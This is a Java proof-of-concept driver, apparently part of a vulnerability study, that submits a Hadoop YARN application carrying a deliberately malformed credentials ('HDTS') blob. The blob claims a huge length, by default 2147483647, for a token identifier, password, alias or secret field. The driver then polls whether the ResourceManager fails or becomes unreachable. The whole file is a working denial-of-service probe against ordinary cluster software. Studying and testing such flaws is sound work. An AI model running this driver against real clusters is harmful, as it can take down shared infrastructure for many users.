// U3 driver (case file §2.5): submits ONE application whose AM ContainerLaunchContext carries a crafted
// Writable "HDTS" tokens blob that claims a length L at one site, then polls the application report.
// Usage: java SubmitClaim --arm <arm> --seq <n> [--site identifier|password|alias|secret] [--len L] [--wellformed]
//        [--poll 60]
// Output: one line per event on stdout, "epoch_ms key=value ..."
import java.io.DataOutputStream;
import java.nio.ByteBuffer;
import java.util.Collections;
import java.util.EnumSet;

import org.apache.hadoop.conf.Configuration;
import org.apache.hadoop.io.DataOutputBuffer;
import org.apache.hadoop.io.Text;
import org.apache.hadoop.io.WritableUtils;
import org.apache.hadoop.security.Credentials;
import org.apache.hadoop.security.token.Token;
import org.apache.hadoop.security.token.TokenIdentifier;
import org.apache.hadoop.yarn.api.records.*;
import org.apache.hadoop.yarn.api.protocolrecords.SubmitApplicationRequest;
import org.apache.hadoop.yarn.api.protocolrecords.impl.pb.SubmitApplicationRequestPBImpl;
import org.apache.hadoop.yarn.client.api.YarnClient;
import org.apache.hadoop.yarn.client.api.YarnClientApplication;
import org.apache.hadoop.yarn.conf.YarnConfiguration;

public class SubmitClaim {
  static void log(String s) { System.out.println(System.currentTimeMillis() + " " + s); System.out.flush(); }

  static String hex(byte[] b, int n) {
    StringBuilder sb = new StringBuilder();
    for (int i = 0; i < n; i++) sb.append(String.format("%02x", b[i]));
    return sb.toString();
  }

  static byte[] crafted(String site, int len) throws Exception {
    DataOutputBuffer o = new DataOutputBuffer();
    o.write(new byte[] {'H', 'D', 'T', 'S'});
    o.writeByte(0);                                   // SerializedFormat.WRITABLE
    switch (site) {
      case "identifier":                              // 1 token, alias "a", identifier length L
        WritableUtils.writeVInt(o, 1);
        WritableUtils.writeVInt(o, 1); o.writeByte('a');
        WritableUtils.writeVInt(o, len);
        break;
      case "password":                                // 1 token, alias "a", identifier 0, password length L
        WritableUtils.writeVInt(o, 1);
        WritableUtils.writeVInt(o, 1); o.writeByte('a');
        WritableUtils.writeVInt(o, 0);
        WritableUtils.writeVInt(o, len);
        break;
      case "alias":                                   // 1 token whose alias Text claims length L
        WritableUtils.writeVInt(o, 1);
        WritableUtils.writeVInt(o, len);
        break;
      case "secret":                                  // 0 tokens, 1 secret, alias "a", value length L
        WritableUtils.writeVInt(o, 0);
        WritableUtils.writeVInt(o, 1);
        WritableUtils.writeVInt(o, 1); o.writeByte('a');
        WritableUtils.writeVInt(o, len);
        break;
      default: throw new IllegalArgumentException("site " + site);
    }
    o.write(new byte[] {1, 2, 3, 4, 5, 6, 7, 8});      // 8 filler bytes
    byte[] r = new byte[o.getLength()];
    System.arraycopy(o.getData(), 0, r, 0, r.length);
    return r;
  }

  static byte[] wellformed() throws Exception {
    Credentials c = new Credentials();
    Token<TokenIdentifier> t = new Token<TokenIdentifier>(new byte[100], new byte[20], new Text("K"), new Text("S"));
    c.addToken(new Text("a"), t);
    DataOutputBuffer o = new DataOutputBuffer();
    c.writeTokenStorageToStream(o);
    byte[] r = new byte[o.getLength()];
    System.arraycopy(o.getData(), 0, r, 0, r.length);
    return r;
  }

  public static void main(String[] a) throws Exception {
    String arm = "x", site = "identifier"; int seq = 0, poll = 60; long len = 2147483647L; boolean wf = false;
    for (int i = 0; i < a.length; i++) {
      switch (a[i]) {
        case "--arm": arm = a[++i]; break;
        case "--seq": seq = Integer.parseInt(a[++i]); break;
        case "--site": site = a[++i]; break;
        case "--len": len = Long.parseLong(a[++i]); break;
        case "--wellformed": wf = true; break;
        case "--poll": poll = Integer.parseInt(a[++i]); break;
        default: throw new IllegalArgumentException(a[i]);
      }
    }
    byte[] blob = wf ? wellformed() : crafted(site, (int) len);
    log("blob arm=" + arm + " seq=" + seq + " site=" + (wf ? "wellformed" : site) + " L=" + (wf ? "-" : len)
        + " bytes=" + blob.length + " hex=" + hex(blob, Math.min(blob.length, 64)) + (blob.length > 64 ? "..." : ""));

    Configuration conf = new YarnConfiguration();
    // client-only retry settings (§2.5), not server constraints
    conf.setLong("yarn.resourcemanager.connect.max-wait.ms", 10000);
    conf.setLong("yarn.resourcemanager.connect.retry-interval.ms", 1000);
    YarnClient yc = YarnClient.createYarnClient();
    yc.init(conf);
    yc.start();
    ApplicationId id = null;
    try {
      YarnClientApplication app = yc.createApplication();
      ApplicationSubmissionContext ctx = app.getApplicationSubmissionContext();
      id = ctx.getApplicationId();
      ctx.setApplicationName("u3-" + arm + "-" + seq);
      ctx.setQueue("default");
      ctx.setResource(Resource.newInstance(1024, 1));
      ContainerLaunchContext clc = ContainerLaunchContext.newInstance(
          Collections.<String, LocalResource>emptyMap(), Collections.<String, String>emptyMap(),
          Collections.singletonList("/bin/true"), null, ByteBuffer.wrap(blob), null);
      ctx.setAMContainerSpec(clc);
      int reqBytes = ((SubmitApplicationRequestPBImpl) SubmitApplicationRequest.newInstance(ctx)).getProto().getSerializedSize();
      log("submit app=" + id + " request_proto_bytes=" + reqBytes);
      yc.submitApplication(ctx);
      log("submitted app=" + id + " outcome=accepted");
    } catch (Throwable t) {
      log("submit_error app=" + id + " " + t.getClass().getName() + ": " + String.valueOf(t.getMessage()).replace('\n', ' '));
      yc.stop();
      return;
    }
    String last = "";
    long end = System.currentTimeMillis() + poll * 1000L;
    while (System.currentTimeMillis() < end) {
      try {
        ApplicationReport r = yc.getApplicationReport(id);
        String s = r.getYarnApplicationState() + "/" + r.getFinalApplicationStatus() + " attempt="
            + r.getCurrentApplicationAttemptId();
        if (!s.equals(last)) { log("state app=" + id + " " + s); last = s; }
        YarnApplicationState st = r.getYarnApplicationState();
        if (st == YarnApplicationState.FAILED || st == YarnApplicationState.KILLED
            || st == YarnApplicationState.FINISHED) {
          log("final app=" + id + " state=" + st + " diag=" + String.valueOf(r.getDiagnostics()).replace("\n", " | "));
          break;
        }
      } catch (Throwable t) {
        log("rm_unreachable app=" + id + " " + t.getClass().getName() + ": "
            + String.valueOf(t.getMessage()).replace('\n', ' '));
        break;
      }
      Thread.sleep(1000);
    }
    yc.stop();
    log("driver_end app=" + id);
  }
}
